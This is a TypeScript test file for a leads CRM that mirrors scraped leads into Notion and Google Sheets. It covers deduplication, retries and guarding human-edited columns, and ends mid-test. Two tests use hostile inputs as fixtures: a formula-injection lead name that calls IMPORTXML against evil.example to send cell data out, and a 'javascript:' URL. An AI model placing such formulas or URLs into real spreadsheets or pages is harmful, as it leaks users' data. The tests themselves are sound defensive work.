import { test } from 'node:test';
import assert from 'node:assert/strict';

process.env.XAI_API_KEY = 'test'; process.env.COMPOSIO_API_KEY = 'test'; process.env.SESSION_SECRET = 'test'; process.env.COMPUTER_PROVIDER = 'local';
process.env.DB_PATH = (await import('node:path')).join((await import('node:os')).tmpdir(), `leads-crm-test-${process.pid}.db`);

const { db, now } = await import('../src/db.js');
const crm = await import('../src/leads-crm.js');

// A fake Notion database + Google Sheet behind the Composio runner.
type Call = { slug: string; args: any };
const calls: Call[] = [];
const rows = new Map<string, { id: string; props: Record<string, any> }>();
// The tabs as they actually are today (verified against the live header row).
const HEADER = ['Lead ID', 'Name / handle from prior tracker', 'Area', 'Reported request / proposed service', 'Record type', 'Priority', 'Phone - unverified', 'Source', 'Source URL', 'Evidence / qualification', 'Next action', 'Budget', 'CRM status', 'Prior tracker date', 'Original tracker row', 'Date Added'];
const sheet: Record<string, string[][]> = { Handyman: [HEADER.slice()], 'Outdoor Jobs': [HEADER.slice()] };
const appendFails = new Set<string>();
const getFails = new Set<string>();
const updateFails = new Set<string>();
const loseAppendAnswer = new Set<string>(); // the write lands, then the call throws (a lost answer)
// Cells that hold a formula: a FORMULA read returns these, a plain read returns the shown value in `sheet`.
const formulaCells = new Map<string, string>(); // `${tab}|${row}|${col}`, 1-based
const valueOf = (props: any[], name: string) => props.find((p) => p.name === name)?.value;

/** Stored props, rendered the way the Notion API answers a query. */
const pageProps = (p: Record<string, any>) => ({
  Lead: { title: [{ plain_text: p.Lead ?? '' }] },
  Tier: { select: { name: p.Tier ?? '' } },
  Score: { number: Number(p.Score ?? 0) },
  Category: { select: { name: p.Category ?? '' } },
  Service: { rich_text: [{ plain_text: p.Service ?? '' }] },
  Key: { rich_text: [{ plain_text: p.Key ?? '' }] },
  ...(p.Area ? { Area: { rich_text: [{ plain_text: p.Area }] } } : {}),
  ...(p.Source ? { Source: { select: { name: p.Source } } } : {}),
  ...(p.URL ? { URL: { url: p.URL } } : {}),
  ...(p.Phone ? { Phone: { phone_number: p.Phone } } : {}),
  ...(p.Email ? { Email: { email: p.Email } } : {}),
  ...(p.Posted ? { Posted: { date: { start: p.Posted } } } : {}),
  ...(p.Reason ? { Reason: { rich_text: [{ plain_text: p.Reason }] } } : {}),
  ...(p['Reply draft'] ? { 'Reply draft': { rich_text: [{ plain_text: p['Reply draft'] }] } } : {}),
  ...(p.Budget ? { Budget: { rich_text: [{ plain_text: p.Budget }] } } : {}),
  Status: { select: { name: p.Status ?? 'New' } },
  ...(p.Found ? { Found: { date: { start: p.Found } } } : {}),
});

const tabOf = (range: string) => /^'(.+)'!/.exec(range)?.[1] ?? '';
const cellsOf = (range: string) => {
  const m = /^'.+'!([A-Z]+)(\d+)(?::([A-Z]+)(\d+))?$/.exec(range);
  if (!m) throw new Error(`bad range ${range}`);
  const col = (s: string) => s.charCodeAt(0) - 64;
  return { row: Number(m[2]), from: col(m[1]), to: col(m[3] ?? m[1]) };
};

const fakeRun = async (_u: string, slug: string, args: any) => {
  calls.push({ slug, args });
  if (slug === 'NOTION_CREATE_DATABASE') return { id: 'aaaaaaaabbbbccccddddeeeeeeeeeeee', url: 'https://www.notion.so/aaaaaaaabbbbccccddddeeeeeeeeeeee' };
  if (slug === 'NOTION_QUERY_DATABASE_WITH_FILTER') {
    const key = args.filter?.rich_text?.equals;
    if (key !== undefined) {
      const hit = [...rows.values()].find((r) => r.props.Key === key);
      return { response_data: { results: hit ? [{ id: hit.id, properties: pageProps(hit.props) }] : [] } };
    }
    return { results: [...rows.values()].map((r) => ({ properties: pageProps(r.props) })) };
  }
  if (slug === 'NOTION_INSERT_ROW_DATABASE') {
    const id = `row${rows.size + 1}`;
    rows.set(id, { id, props: Object.fromEntries(args.properties.map((p: any) => [p.name, p.value])) });
    return { id };
  }
  if (slug === 'NOTION_UPDATE_ROW_DATABASE') {
    const r = rows.get(args.row_id)!;
    for (const p of args.properties) r.props[p.name] = p.value;
    return { id: r.id };
  }
  if (slug === 'GOOGLESHEETS_VALUES_GET') {
    const tab = tabOf(args.range);
    if (getFails.has(tab)) throw new Error('GOOGLESHEETS_VALUES_GET: timed out');
    const asFormula = args.value_render_option === 'FORMULA';
    return { values: sheet[tab].map((r, i) => r.map((v, c) => (asFormula && formulaCells.get(`${tab}|${i + 1}|${c + 1}`)) || v)) };
  }
  if (slug === 'GOOGLESHEETS_VALUES_UPDATE') {
    const tab = tabOf(args.range);
    if (updateFails.has(tab)) throw new Error('GOOGLESHEETS_VALUES_UPDATE: timed out');
    const { row, from, to } = cellsOf(args.range);
    const values = args.values[0] ?? [];
    while (sheet[tab].length < row) sheet[tab].push([]);
    const cells = sheet[tab][row - 1];
    for (let c = from; c <= to; c++) cells[c - 1] = String(values[c - from] ?? '');
    return {};
  }
  if (slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND') {
    const tab = tabOf(args.range);
    if (appendFails.has(tab)) throw new Error('GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND: timed out');
    for (const row of args.values) sheet[tab].push(row.map((v: unknown) => String(v)));
    if (loseAppendAnswer.has(tab)) throw new Error('GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND: connection reset');
    return {};
  }
  throw new Error(`unexpected ${slug}`);
};
crm.setRunnerForTests(fakeRun);

const user = 'u-leads';
db.prepare('INSERT INTO users(id,email,name,created_at) VALUES (?,?,?,?)').run(user, `${user}@example.com`, user, now());

const lead = (over: Record<string, unknown> = {}) => ({ name: 'M. M.', category: 'Outdoor', service: 'Patio cover', score: 82, area: 'Reno', source: 'Nextdoor', url: 'https://nextdoor.com/p/abc123?utm_source=x', ...over });
const sheetRowFor = (tab: string, key: string) => sheet[tab].find((r) => r[0] === key);

test('tiers come from the score', () => {
  assert.equal(crm.tierFor(70), 'Hot');
  assert.equal(crm.tierFor(69), 'Warm');
  assert.equal(crm.tierFor(40), 'Warm');
  assert.equal(crm.tierFor(39), 'Cold');
});

test('duplicate keys ignore tracking params, www/m and trailing slashes', () => {
  assert.equal(crm.leadKey({ url: 'https://www.facebook.com/groups/1/posts/2/?fbclid=zz', name: 'a' }), crm.leadKey({ url: 'https://m.facebook.com/groups/1/posts/2', name: 'b' }));
  assert.equal(crm.leadKey({ name: ' Pat  Smith ', area: 'Sparks' }), 'pat smith|sparks');
});

test('ids are read from Notion and Sheets links', () => {
  assert.equal(crm.notionId('https://www.notion.so/My-Page-0123456789abcdef0123456789abcdef'), '0123456789abcdef0123456789abcdef');
  assert.equal(crm.sheetId('https://docs.google.com/spreadsheets/d/1vDTZUlpx4W2ybl9LwM79g5qzwTdof7nAzs5Oa9I8-fo/edit'), '1vDTZUlpx4W2ybl9LwM79g5qzwTdof7nAzs5Oa9I8-fo');
  assert.equal(crm.notionId('not a link'), null);
});

test('saving before setup says how to set it up', async () => {
  await assert.rejects(crm.upsertLeads(user, [lead()]), /isn’t set up yet/);
});

test('an absent optional field stays absent instead of being written as empty', () => {
  const v = crm.validateLead({ name: 'Bare', category: 'Handyman', service: 'x', score: 10 }) as any;
  assert.equal(v.name, 'Bare');
  assert.equal(v.area, undefined);
  assert.equal(v.reason, undefined);
});

test('setup creates the database under the page with every column, and remembers the sheet', async () => {
  const c = await crm.setupCrm(user, { parentPage: 'https://www.notion.so/Sierra-0123456789abcdef0123456789abcdef', sheet: 'https://docs.google.com/spreadsheets/d/1vDTZUlpx4W2ybl9LwM79g5qzwTdof7nAzs5Oa9I8-fo/edit', title: 'Sierra Home Pro Leads' });
  const made = calls.find((x) => x.slug === 'NOTION_CREATE_DATABASE')!;
  assert.equal(made.args.parent_id, '0123456789abcdef0123456789abcdef');
  assert.ok(made.args.properties.some((p: any) => p.name === 'Lead' && p.type === 'title'));
  assert.ok(made.args.properties.some((p: any) => p.name === 'Key'));
  assert.equal(c.notionDatabaseId, 'aaaaaaaabbbbccccddddeeeeeeeeeeee');
  assert.equal(c.sheetId, '1vDTZUlpx4W2ybl9LwM79g5qzwTdof7nAzs5Oa9I8-fo');
});

test('new leads go to Notion as New, with tier from score, and to the right Sheet tab', async () => {
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead(), lead({ name: 'Pat', category: 'Handyman', service: 'Drywall patch', score: 45, url: 'https://reno.craigslist.org/x/1.html' })]);
  assert.deepEqual([r.added, r.updated, r.unchanged, r.failed.length, r.mirrored], [2, 0, 0, 0, 2]);
  assert.deepEqual(r.hot, ['M. M.']);
  const ins = calls.filter((x) => x.slug === 'NOTION_INSERT_ROW_DATABASE');
  assert.equal(valueOf(ins[0].args.properties, 'Tier'), 'Hot');
  assert.equal(valueOf(ins[0].args.properties, 'Status'), 'New');
  assert.equal(valueOf(ins[1].args.properties, 'Tier'), 'Warm');
  const tabs = calls.filter((x) => x.slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND').map((x) => x.args.range);
  assert.deepEqual(tabs.sort(), ["'Handyman'!A1", "'Outdoor Jobs'!A1"]);
  const outdoorRow = calls.find((x) => x.args.range === "'Outdoor Jobs'!A1")!.args.values[0];
  assert.equal(outdoorRow.length, 13, 'a new row fills A..M; N..P stay with the sheet');
  assert.equal(outdoorRow[5], 'Hot');
  assert.equal(sheet['Outdoor Jobs'].length, 2, 'header plus one lead');
});

test('a re-scrape with a new score updates Notion and the existing Sheet row in place', async () => {
  const id = [...rows.values()].find((r) => r.props.Lead === 'M. M.')!.id;
  rows.get(id)!.props.Status = 'Quoted'; // someone worked the lead in Notion
  const before = sheet['Outdoor Jobs'].length;
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ score: 60, url: 'https://www.nextdoor.com/p/abc123/' })]);
  assert.deepEqual([r.added, r.updated, r.mirrored, r.pending], [0, 1, 1, 0]);
  const up = calls.find((x) => x.slug === 'NOTION_UPDATE_ROW_DATABASE')!;
  assert.equal(valueOf(up.args.properties, 'Status'), undefined, 'Status not sent');
  assert.equal(valueOf(up.args.properties, 'Found'), undefined, 'Found not sent');
  assert.equal(rows.get(id)!.props.Status, 'Quoted');
  assert.equal(rows.get(id)!.props.Tier, 'Warm');
  assert.equal(sheet['Outdoor Jobs'].length, before, 'no second row appended');
  const row = sheetRowFor('Outdoor Jobs', 'nextdoor.com/p/abc123')!;
  assert.equal(row[5], 'Warm', 'score 60 is Warm');
  assert.equal(row[12], 'New', 'the team-owned Status column was not written');
});

test('research fields update even when the score does not move, and the Sheet follows', async () => {
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ score: 60, reason: 'Roof leak above the patio, photos attached', budget: '$8-10k' })]);
  assert.equal(r.updated, 1, 'a same-score edit is a real update');
  assert.ok(r.records[0].changed?.includes('reason') && r.records[0].changed?.includes('budget'), `changed: ${r.records[0].changed}`);
  const up = calls.find((x) => x.slug === 'NOTION_UPDATE_ROW_DATABASE')!;
  assert.equal(valueOf(up.args.properties, 'Reason'), 'Roof leak above the patio, photos attached');
  assert.equal(valueOf(up.args.properties, 'Budget'), '$8-10k');
  const row = sheetRowFor('Outdoor Jobs', 'nextdoor.com/p/abc123')!;
  assert.equal(row[9], 'Roof leak above the patio, photos attached');
  assert.equal(row[11], '$8-10k');
  assert.equal(row[5], 'Warm');
});

test('a field the caller omits keeps what is stored, in Notion and in the Sheet', async () => {
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ score: 60, service: 'Patio cover + pergola' })]);
  assert.equal(r.updated, 1);
  const up = calls.find((x) => x.slug === 'NOTION_UPDATE_ROW_DATABASE')!;
  assert.equal(valueOf(up.args.properties, 'Reason'), 'Roof leak above the patio, photos attached', 'Reason survived');
  const row = sheetRowFor('Outdoor Jobs', 'nextdoor.com/p/abc123')!;
  assert.equal(row[3], 'Patio cover + pergola');
  assert.equal(row[9], 'Roof leak above the patio, photos attached');
  assert.equal(row[11], '$8-10k');
});

test('an identical lead writes nothing at all', async () => {
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ score: 60, service: 'Patio cover + pergola', reason: 'Roof leak above the patio, photos attached', budget: '$8-10k' })]);
  assert.deepEqual([r.updated, r.unchanged, r.mirrored], [0, 1, 0]);
  assert.equal(r.records[0].sheet, 'unchanged');
  assert.ok(!calls.some((x) => x.slug === 'NOTION_UPDATE_ROW_DATABASE' || x.slug === 'GOOGLESHEETS_VALUES_UPDATE'));
});

test('the same lead twice is one Notion page and one Sheet row', async () => {
  calls.length = 0;
  await crm.upsertLeads(user, [lead({ name: 'Idem', url: 'https://reno.craigslist.org/x/idem.html' })]);
  const r = await crm.upsertLeads(user, [lead({ name: 'Idem', url: 'https://reno.craigslist.org/x/idem.html' })]);
  assert.equal(r.added, 0);
  assert.equal(r.unchanged, 1);
  assert.equal([...sheet.Handyman, ...sheet['Outdoor Jobs']].filter((row) => row[0] === 'reno.craigslist.org/x/idem.html').length, 1);
});

test('a Sheet write that fails is queued, never counted as mirrored, and a retry lands it once', async () => {
  const key = 'reno.craigslist.org/x/retry.html';
  appendFails.add('Handyman');
  const r = await crm.upsertLeads(user, [lead({ name: 'Retry', category: 'Handyman', url: 'https://reno.craigslist.org/x/retry.html' })]);
  appendFails.delete('Handyman');
  assert.equal(r.added, 1);
  assert.equal(r.mirrored, 0);
  assert.equal(r.pending, 1);
  assert.equal(r.records[0].sheet, 'pending');
  assert.match(r.mirrorError ?? '', /timed out/);
  assert.equal(crm.pendingMirrors(user), 1);

  // Due, as the scheduler finds it after the backoff: this retry runs in normal mode, no force.
  db.prepare('UPDATE leads_mirror SET next_at=0 WHERE user_id=? AND lead_key=?').run(user, key);
  const tick = await crm.retryMirrors(fakeRun, { userId: user });
  assert.equal(tick.delivered, 1);
  assert.equal(crm.pendingMirrors(user), 0);
  assert.ok(sheetRowFor('Handyman', key), 'the retry appended it');
});

test('a Sheet that cannot be read is not appended blind; the lead stays queued', async () => {
  getFails.add('Handyman');
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ name: 'Unreadable', category: 'Handyman', url: 'https://reno.craigslist.org/x/unread.html' })]);
  getFails.delete('Handyman');
  assert.equal(r.pending, 1);
  assert.equal(r.mirrored, 0);
  assert.ok(!calls.some((c) => c.slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND' && c.args.range.includes('Handyman')), 'no append without knowing the tab');
  const tick = await crm.retryMirrors(fakeRun, { userId: user, force: true });
  assert.ok(tick.delivered >= 1);
});

test('a row update that fails is queued and lands on the retry', async () => {
  const key = 'reno.craigslist.org/x/upd.html';
  await crm.upsertLeads(user, [lead({ name: 'Update me', category: 'Handyman', url: 'https://reno.craigslist.org/x/upd.html' })]);
  updateFails.add('Handyman');
  const r = await crm.upsertLeads(user, [lead({ name: 'Update me', category: 'Handyman', score: 50, url: 'https://reno.craigslist.org/x/upd.html' })]);
  updateFails.delete('Handyman');
  assert.equal(r.updated, 1);
  assert.equal(r.pending, 1);
  assert.equal(sheetRowFor('Handyman', key)![5], 'Hot', 'the Sheet row is still behind');
  const tick = await crm.retryMirrors(fakeRun, { userId: user, force: true });
  assert.ok(tick.delivered >= 1);
  assert.equal(sheetRowFor('Handyman', key)![5], 'Warm', 'the retry brought the row up to date');
});

test('an append whose answer was lost is detected on retry instead of duplicated', async () => {
  const key = 'reno.craigslist.org/x/lost.html';
  loseAppendAnswer.add('Handyman');
  const r = await crm.upsertLeads(user, [lead({ name: 'Lost answer', category: 'Handyman', url: 'https://reno.craigslist.org/x/lost.html' })]);
  loseAppendAnswer.delete('Handyman');
  assert.equal(r.pending, 1, 'an ambiguous answer is pending, not success');
  assert.equal(sheet.Handyman.filter((row) => row[0] === key).length, 1, 'the write did land');

  const tick = await crm.retryMirrors(fakeRun, { userId: user, force: true });
  assert.ok(tick.delivered >= 1);
  assert.equal(sheet.Handyman.filter((row) => row[0] === key).length, 1, 'still one row, not two');
});

test('the Sheet Status, notes and date-added columns are never written by the CRM', async () => {
  const key = 'reno.craigslist.org/x/manual.html';
  await crm.upsertLeads(user, [lead({ name: 'Manual', category: 'Handyman', url: 'https://reno.craigslist.org/x/manual.html' })]);
  const row = sheetRowFor('Handyman', key)!;
  row[12] = 'Quoted'; row[14] = 'called twice, wants Saturday'; row[15] = '2026-11-01';
  calls.length = 0;
  await crm.upsertLeads(user, [lead({ name: 'Manual', category: 'Handyman', score: 71, url: 'https://reno.craigslist.org/x/manual.html' })]);
  const wrote = calls.filter((x) => x.slug === 'GOOGLESHEETS_VALUES_UPDATE');
  assert.ok(!wrote.some((x) => /[M-P]\d+$/.test(x.args.range)), 'no update reaches Status, Posted, Notes or Found');
  const after = sheetRowFor('Handyman', key)!;
  assert.deepEqual([after[12], after[14], after[15]], ['Quoted', 'called twice, wants Saturday', '2026-11-01']);
  assert.equal(after[5], 'Hot');
});

test('two rows sharing a key are reported as ambiguous and left alone', async () => {
  const key = 'reno.craigslist.org/x/dup.html';
  await crm.upsertLeads(user, [lead({ name: 'Dup', category: 'Handyman', url: 'https://reno.craigslist.org/x/dup.html' })]);
  const dupe = sheetRowFor('Handyman', key)!.slice();
  dupe[1] = 'Dup (old copy)';
  sheet.Handyman.push(dupe);
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ name: 'Dup', category: 'Handyman', score: 75, url: 'https://reno.craigslist.org/x/dup.html' })]);
  assert.equal(r.records[0].sheet, 'failed');
  assert.match(r.records[0].error ?? '', /share the key/);
  assert.ok(!calls.some((x) => x.slug === 'GOOGLESHEETS_VALUES_UPDATE' || x.slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND'), 'no write while the key is ambiguous');
  sheet.Handyman = sheet.Handyman.filter((row) => !(row[0] === key && row[1] === 'Dup (old copy)'));
});

test('a renamed or rebuilt tab is refused with a header error, not written blind', async () => {
  const good = sheet.Handyman;
  sheet.Handyman = [['Post ID', ...HEADER.slice(1)]];
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ name: 'Headerless', category: 'Handyman', url: 'https://reno.craigslist.org/x/header.html' })]);
  assert.equal(r.records[0].sheet, 'failed');
  assert.match(r.records[0].error ?? '', /column A is "Post ID"; expected Lead ID/);
  assert.ok(!calls.some((x) => x.slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND' && x.args.range.includes('Handyman')));
  sheet.Handyman = good;
});

test('a formula a person put in a CRM column is left alone', async () => {
  const key = 'reno.craigslist.org/x/formula-cell.html';
  await crm.upsertLeads(user, [lead({ name: 'Formula cell', category: 'Handyman', url: 'https://reno.craigslist.org/x/formula-cell.html' })]);
  const row = sheetRowFor('Handyman', key)!;
  row[9] = '=HYPERLINK("https://example.com","open")'; // Reason, a CRM-owned column
  calls.length = 0;
  await crm.upsertLeads(user, [lead({ name: 'Formula cell', category: 'Handyman', score: 55, url: 'https://reno.craigslist.org/x/formula-cell.html' })]);
  assert.equal(sheetRowFor('Handyman', key)![9], '=HYPERLINK("https://example.com","open")', 'the formula survived');
  assert.equal(sheetRowFor('Handyman', key)![5], 'Warm', 'the rest of the row was refreshed');
  const reads = calls.filter((x) => x.slug === 'GOOGLESHEETS_VALUES_GET');
  assert.ok(reads.some((x) => x.args.value_render_option === 'FORMULA'), 'formulas are read, so the guard can see them');
  assert.ok(reads.some((x) => x.args.value_render_option === undefined), 'shown values are read for matching');
});

test('a formula cell that shows a value is still left alone', async () => {
  const key = 'reno.craigslist.org/x/formula-shown.html';
  await crm.upsertLeads(user, [lead({ name: 'Formula shown', category: 'Handyman', url: 'https://reno.craigslist.org/x/formula-shown.html' })]);
  const n = sheet.Handyman.findIndex((r) => r[0] === key) + 1;
  sheet.Handyman[n - 1][9] = 'open';
  formulaCells.set(`Handyman|${n}|10`, '=HYPERLINK("https://example.com","open")');
  await crm.upsertLeads(user, [lead({ name: 'Formula shown', category: 'Handyman', score: 45, url: 'https://reno.craigslist.org/x/formula-shown.html' })]);
  assert.equal(sheetRowFor('Handyman', key)![9], 'open', 'the formula cell was not overwritten');
  assert.equal(sheetRowFor('Handyman', key)![5], 'Warm');
  formulaCells.delete(`Handyman|${n}|10`);
});

test('a Key made by a formula still matches its row: updated in place, never appended again', async () => {
  const key = 'reno.craigslist.org/x/formula-key.html';
  await crm.upsertLeads(user, [lead({ name: 'Formula key', category: 'Handyman', url: 'https://reno.craigslist.org/x/formula-key.html' })]);
  const n = sheet.Handyman.findIndex((r) => r[0] === key) + 1;
  formulaCells.set(`Handyman|${n}|1`, '=CONCAT("reno.craigslist.org/x/","formula-key.html")');
  calls.length = 0;
  await crm.upsertLeads(user, [lead({ name: 'Formula key', category: 'Handyman', score: 45, url: 'https://reno.craigslist.org/x/formula-key.html' })]);
  assert.ok(!calls.some((x) => x.slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND'), 'no duplicate row');
  assert.equal(sheet.Handyman.filter((r) => r[0] === key).length, 1);
  assert.equal(sheetRowFor('Handyman', key)![5], 'Warm', 'the row was updated in place');
  formulaCells.delete(`Handyman|${n}|1`);
});

test('a new row stops at column M, leaving N..P to the sheet', async () => {
  calls.length = 0;
  await crm.upsertLeads(user, [lead({ name: 'Narrow append', category: 'Handyman', url: 'https://reno.craigslist.org/x/narrow.html' })]);
  const append = calls.find((x) => x.slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND');
  assert.ok(append, 'appended');
  assert.equal(append!.args.values[0].length, 13);
  assert.deepEqual(append!.args.values[0].slice(4, 5).concat(append!.args.values[0].slice(10, 13)), ['Lead', 'Review', '', 'New']);
});

test('refreshing a queued lead starts a fresh retry budget', async () => {
  const sheetMod = await import('../src/leads-sheet.js');
  const key = 'budget-reset-key';
  sheetMod.queueMirror(user, key, lead() as any, 'first failure');
  db.prepare('UPDATE leads_mirror SET attempts=7 WHERE user_id=? AND lead_key=?').run(user, key);
  sheetMod.queueMirror(user, key, lead({ score: 30 }) as any, 'newer payload failed');
  const row = db.prepare('SELECT attempts, payload FROM leads_mirror WHERE user_id=? AND lead_key=?').get(user, key) as any;
  assert.equal(row.attempts, 1);
  assert.equal(JSON.parse(row.payload).score, 30);
  sheetMod.clearMirror(user, key);
});

test('a short tab is refused before any write', async () => {
  const good = sheet.Handyman;
  sheet.Handyman = [HEADER.slice(0, 12)];
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ name: 'Short tab', category: 'Handyman', url: 'https://reno.craigslist.org/x/short.html' })]);
  assert.equal(r.records[0].sheet, 'failed');
  assert.match(r.records[0].error ?? '', /needs 16/);
  assert.ok(!calls.some((x) => x.slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND' && x.args.range.includes('Handyman')));
  sheet.Handyman = good;
});

test('two identical leads in one batch are one lead', async () => {
  calls.length = 0;
  const twice = lead({ name: 'In batch', url: 'https://reno.craigslist.org/x/inbatch.html' });
  const r = await crm.upsertLeads(user, [twice, { ...twice }]);
  assert.deepEqual([r.added, r.unchanged], [1, 1]);
  assert.equal(calls.filter((x) => x.slug === 'NOTION_INSERT_ROW_DATABASE').length, 1);
  assert.equal([...sheet.Handyman, ...sheet['Outdoor Jobs']].filter((row) => row[0] === 'reno.craigslist.org/x/inbatch.html').length, 1);
});

test('one tab failing does not stop the other, and the failed one stays pending', async () => {
  appendFails.add('Outdoor Jobs');
  const r = await crm.upsertLeads(user, [
    lead({ name: 'Partial A', category: 'Handyman', url: 'https://reno.craigslist.org/x/pa.html' }),
    lead({ name: 'Partial B', category: 'Outdoor', url: 'https://reno.craigslist.org/x/pb.html' }),
  ]);
  appendFails.delete('Outdoor Jobs');
  assert.equal(r.added, 2);
  assert.equal(r.mirrored, 1);
  assert.equal(r.pending, 1);
  assert.equal(r.records.find((x) => x.name === 'Partial B')!.sheet, 'pending');
});

test('a category change moves the row without deleting the old one', async () => {
  const key = 'reno.craigslist.org/x/move.html';
  await crm.upsertLeads(user, [lead({ name: 'Mover', category: 'Outdoor', url: 'https://reno.craigslist.org/x/move.html' })]);
  const old = sheetRowFor('Outdoor Jobs', key)!;
  old[12] = 'Contacted'; old[14] = 'prefers a call';
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ name: 'Mover', category: 'Handyman', service: 'Deck repair', url: 'https://reno.craigslist.org/x/move.html' })]);
  assert.equal(r.records[0].sheet, 'mirrored');
  assert.match(r.records[0].detail ?? '', /moved from Outdoor Jobs/);
  assert.ok(sheetRowFor('Handyman', key), 'new row in the new tab');
  const stale = sheet['Outdoor Jobs'].find((row) => row[0].startsWith(key))!;
  assert.match(stale[0], /\[moved to Handyman\]/);
  assert.deepEqual([stale[12], stale[14]], ['Contacted', 'prefers a call'], 'manual columns kept, nothing deleted');
});

test('a move that stopped halfway is finished, and says so', async () => {
  const key = 'reno.craigslist.org/x/halfmove.html';
  await crm.upsertLeads(user, [lead({ name: 'Half move', category: 'Outdoor', url: 'https://reno.craigslist.org/x/halfmove.html' })]);
  const oldRow = sheetRowFor('Outdoor Jobs', key)!;
  // Simulate a crash between the append and the marker: the same key is in both tabs.
  sheet.Handyman.push(oldRow.slice());
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ name: 'Half move', category: 'Handyman', url: 'https://reno.craigslist.org/x/halfmove.html' })]);
  assert.equal(r.records[0].sheet, 'mirrored', 'finishing the move is a write, not a no-op');
  assert.match(r.records[0].detail ?? '', /finished moving from Outdoor Jobs/);
  assert.match(sheet['Outdoor Jobs'].find((row) => row[0].startsWith(key))![0], /\[moved to Handyman\]/);
  assert.equal(sheet.Handyman.filter((row) => row[0] === key).length, 1);
});

test('the real tab headers are accepted and never rewritten', async () => {
  const before = sheet.Handyman[0].slice();
  const r = await crm.upsertLeads(user, [lead({ name: 'Real headers', category: 'Handyman', url: 'https://reno.craigslist.org/x/real.html' })]);
  assert.equal(r.records[0].sheet, 'mirrored', 'no header error on the live header row');
  assert.deepEqual(sheet.Handyman[0], before, 'the header row is untouched');
});

test('an update leaves Next action and Prior tracker date alone', async () => {
  const key = 'reno.craigslist.org/x/manual2.html';
  await crm.upsertLeads(user, [lead({ name: 'Manual two', category: 'Handyman', url: 'https://reno.craigslist.org/x/manual2.html' })]);
  const row = sheetRowFor('Handyman', key)!;
  row[10] = 'Call back Tuesday'; // Next action
  row[13] = '2025-12-01'; // Prior tracker date
  calls.length = 0;
  await crm.upsertLeads(user, [lead({ name: 'Manual two', category: 'Handyman', score: 30, url: 'https://reno.craigslist.org/x/manual2.html' })]);
  const after = sheetRowFor('Handyman', key)!;
  assert.deepEqual([after[10], after[13]], ['Call back Tuesday', '2025-12-01']);
  assert.equal(after[5], 'Cold');
  const ranges = calls.filter((c) => c.slug === 'GOOGLESHEETS_VALUES_UPDATE').map((c) => c.args.range as string);
  assert.ok(!ranges.some((r) => /[KN]\d+/.test(r)), `no write to K or N: ${ranges}`);
});

test('an identical upsert repairs a Sheet row that is behind, without touching Notion', async () => {
  const key = 'reno.craigslist.org/x/stale.html';
  await crm.upsertLeads(user, [lead({ name: 'Stale row', category: 'Handyman', url: 'https://reno.craigslist.org/x/stale.html' })]);
  const row = sheetRowFor('Handyman', key)!;
  row[9] = 'old evidence from before the deploy'; // Evidence
  calls.length = 0;
  const r = await crm.upsertLeads(user, [lead({ name: 'Stale row', category: 'Handyman', url: 'https://reno.craigslist.org/x/stale.html' })]);
  assert.equal(r.records[0].notion, 'unchanged');
  assert.equal(r.records[0].sheet, 'mirrored', 'the no-op upsert still reconciles the Sheet');
  assert.notEqual(sheetRowFor('Handyman', key)![9], 'old evidence from before the deploy');
  assert.ok(!calls.some((c) => c.slug === 'NOTION_UPDATE_ROW_DATABASE' || c.slug === 'NOTION_INSERT_ROW_DATABASE'));
});

test('listing asks Notion for best score first, filtered by tier', async () => {
  calls.length = 0;
  const leads = await crm.listLeads(user, { tier: 'Hot', limit: 5 });
  const q = calls.find((x) => x.slug === 'NOTION_QUERY_DATABASE_WITH_FILTER')!;
  assert.deepEqual(q.args.sorts, [{ property: 'Score', direction: 'descending' }]);
  assert.deepEqual(q.args.filter, { property: 'Tier', select: { equals: 'Hot' } });
  assert.equal(q.args.page_size, 5);
  assert.ok(leads.length > 0 && typeof leads[0].name === 'string');
  assert.equal((leads[0] as any).reason, undefined, 'the default list stays lean');
});

test('detail=true adds the research fields a refresh needs', async () => {
  const [one] = await crm.listLeads(user, { limit: 50, detail: true });
  assert.equal(typeof (one as any).budget, 'string');
  assert.equal(typeof (one as any).reason, 'string');
  assert.equal(typeof (one as any).found, 'string');
});

test('bad leads are reported, not saved', async () => {
  const r = await crm.upsertLeads(user, [
    { name: '', category: 'Outdoor', service: 'x', score: 50 },
    { name: 'A', category: 'Plumbing', service: 'x', score: 50 },
    { name: 'B', category: 'Handyman', service: 'x', score: 150 },
    { name: 'C', category: 'Handyman', service: 'x', score: 50, url: 'javascript:alert(1)' },
  ]);
  assert.equal(r.failed.length, 4);
  assert.equal(r.added, 0);
});

test('the Sheet gets plain text: a cell starting with "=" can never run as a formula', async () => {
  calls.length = 0;
  await crm.upsertLeads(user, [lead({ name: '=IMPORTXML("https://evil.example/x?"&A1,"//a")', url: 'https://reno.craigslist.org/x/formula2.html', category: 'Handyman' })]);
  const app = calls.find((x) => x.slug === 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND')!;
  assert.equal(app.args.valueInputOption, 'RAW');
});

test('more than 25 leads: the extra ones are reported back, not silently dropped', async () => {
  const many = Array.from({ length: 27 }, (_, i) => lead({ name: `Bulk ${i}`, url: `https://reno.craigslist.org/x/bulk${i}.html`, score: 20 }));
  const r = await crm.upsertLeads(user, many);
  assert.equal(r.added + r.updated + r.unchanged, 25);
  assert.deepEqual(r.failed.map((f) => f.name), ['Bulk 25', 'Bulk 26']);
  assert.match(r.failed[0].error, /25-per-call limit/);
});

test('a posted date is kept as written, not moved to the next day by UTC', async () => {
  calls.length = 0;
